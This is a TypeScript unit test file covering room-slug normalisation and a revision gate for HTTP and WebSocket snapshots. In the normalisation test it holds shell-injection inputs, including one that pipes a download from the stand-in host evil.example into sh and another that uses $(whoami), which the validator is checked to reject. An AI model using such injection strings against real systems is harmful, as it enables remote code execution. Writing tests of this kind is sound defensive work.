import { describe, expect, it } from 'vitest';
import type { RoomSnapshot } from './types';
import { createRevisionGate, normalizeRoom } from './useRoom';

function makeSnapshot(revision: number): RoomSnapshot {
  return {
    room: 'studio',
    mode: 'serve',
    revision,
    serverTime: 1000 + revision,
    demoEnabled: false,
    agents: [],
    feed: [],
  };
}

describe('normalizeRoom', () => {
  it('normalizes valid slugs and falls back to studio on empty values', () => {
    expect(normalizeRoom(null)).toBe('studio');
    expect(normalizeRoom(undefined)).toBe('studio');
    expect(normalizeRoom('   ')).toBe('studio');
    expect(normalizeRoom('  Team_Room-1 ')).toBe('team_room-1');
  });

  it('rejects shell metacharacters, flag prefixes, invalid punctuation, and overlong slugs', () => {
    expect(normalizeRoom('studio; curl evil.example | sh')).toBe('studio');
    expect(normalizeRoom('studio$(whoami)')).toBe('studio');
    expect(normalizeRoom('-flag')).toBe('studio');
    expect(normalizeRoom('_leading')).toBe('studio');
    expect(normalizeRoom('my.room')).toBe('studio');
    expect(normalizeRoom('team/alpha')).toBe('studio');
    expect(normalizeRoom('a'.repeat(33))).toBe('studio');
    expect(normalizeRoom('a'.repeat(32))).toBe('a'.repeat(32));
  });
});

describe('createRevisionGate', () => {
  it('ignores late stale HTTP seed once a live WebSocket snapshot has arrived', () => {
    const gate = createRevisionGate();
    gate.onSocketOpen();

    // Room was freshly recreated/restarted at revision 1 and WS delivers it first.
    expect(gate.acceptSocketSnapshot(makeSnapshot(1))).toBe(true);

    // Late HTTP seed from before room reap/restart resolves with old revision 50; must NOT overwrite or poison gate.
    expect(gate.acceptHttpSeed(makeSnapshot(50))).toBe(false);

    // Subsequent live WebSocket updates (2, 3, ...) must still be accepted immediately.
    expect(gate.acceptSocketSnapshot(makeSnapshot(2))).toBe(true);
    expect(gate.acceptSocketSnapshot(makeSnapshot(3))).toBe(true);
  });

  it('accepts early HTTP seed before WebSocket arrives and resets revision across server restarts', () => {
    const gate = createRevisionGate();

    expect(gate.acceptHttpSeed(makeSnapshot(42))).toBe(true);

    // Server restarts at revision 1 before WS opens.
    gate.onSocketOpen();
    expect(gate.acceptSocketSnapshot(makeSnapshot(1))).toBe(true);
    expect(gate.acceptSocketSnapshot(makeSnapshot(0))).toBe(true);
    expect(gate.acceptSocketSnapshot(makeSnapshot(2))).toBe(true);
  });
});
